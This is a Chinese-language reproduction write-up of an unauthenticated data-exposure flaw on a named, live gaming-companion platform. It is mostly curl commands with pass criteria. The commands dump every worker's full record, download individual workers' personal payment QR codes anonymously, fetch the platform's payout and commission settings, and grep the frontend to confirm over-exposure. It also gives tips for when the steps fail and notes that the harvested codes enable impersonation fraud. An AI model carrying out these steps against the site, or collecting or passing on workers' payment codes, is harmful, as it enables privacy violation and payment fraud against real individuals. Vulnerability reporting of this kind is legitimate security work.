# /api/players 未授权过度字段暴露（打手资金字段 + 个人收款二维码）复现文档

## 前置条件
- 目标为陪玩/打手类平台（本条实测于 https://dcgame.club，nginx/1.18.0 + Express 后端）
- 无需任何账号、Cookie、Token，公网直接可达
- 证据基线时间：2026-11-06 16:33–16:50 CST

## 请求与判据
1) 未授权整行回吐（主判据）：
```
curl -s https://<TARGET>/api/players
```
判据：HTTP 200 + application/json（本靶 1879B），`data[]` 为全部已上架打手的整行记录，
关注前端不消费的资金类字段：
- share_rate：分成比例（实测 55 / 60）
- deposit：保证金
- fee_paid、growth、total_orders
- pay_qrcode：打手个人收款二维码图片 URL（如 /uploads/payqr-1793116438586-4df199a5.jpg）

2) 收款码匿名可下载（证明是真实收款信息而非死字符串）：
```
curl -s -o /dev/null -w '%{http_code} %{content_type} %{size_download}\n' \
  https://<TARGET>/uploads/payqr-1793116438586-4df199a5.jpg
```
判据：HTTP 200 + image/jpeg + 数百 KB（本靶 698563B），响应带 etag / last-modified。

3) 同一未授权公开面泄露平台资金业务配置：
```
curl -s https://<TARGET>/api/shop-config
```
判据：HTTP 200，settings 含 deposit_min（保证金门槛，实测 "300"）、deposit_return_orders、
half_settle_rate、promo_rate_0/1/2（"5"/"8"/"10"）、promo_dividend_rate、wheel_daily_budget，
anchors[].commission_rate（打手佣金比例，实测 10）。

4) 定性「服务端过度暴露而非业务所需」（关键反证步骤）：
```
curl -s https://<TARGET>/h5/app.js | grep -c 'pay_qrcode'
curl -s https://<TARGET>/h5/app.js | grep -c 'share_rate'
curl -s https://<TARGET>/h5/app.js | grep -c 'deposit'
curl -s https://<TARGET>/h5/app.js | grep -c 'fee_paid'
```
判据：四项计数全为 0 ⇒ 前端列表与详情均不消费这些字段，
坐实是服务端 SELECT * 直接回吐的过度字段暴露。

## 失败时的常见原因
- /api/players 返回 401/403 或字段被裁剪 ⇒ 站点已修补或加了字段白名单，本条不成立；
- 个别记录 pay_qrcode 为空串（该打手未上传）⇒ 换其它记录的 pay_qrcode 再验下载；
- 命中 CDN/静态缓存拿到旧数据 ⇒ 加随机 query 参数或对比 etag/last-modified。

## 危害与用途
- 未登录者可批量收集他人收款码与结算参数（share_rate/deposit/total_orders），
  可用于冒充打手收款实施诈骗；
- /api/shop-config 提供平台保证金门槛、返单规则、分成与佣金比例，
  可直接作为打款/出金链路还原的参数来源。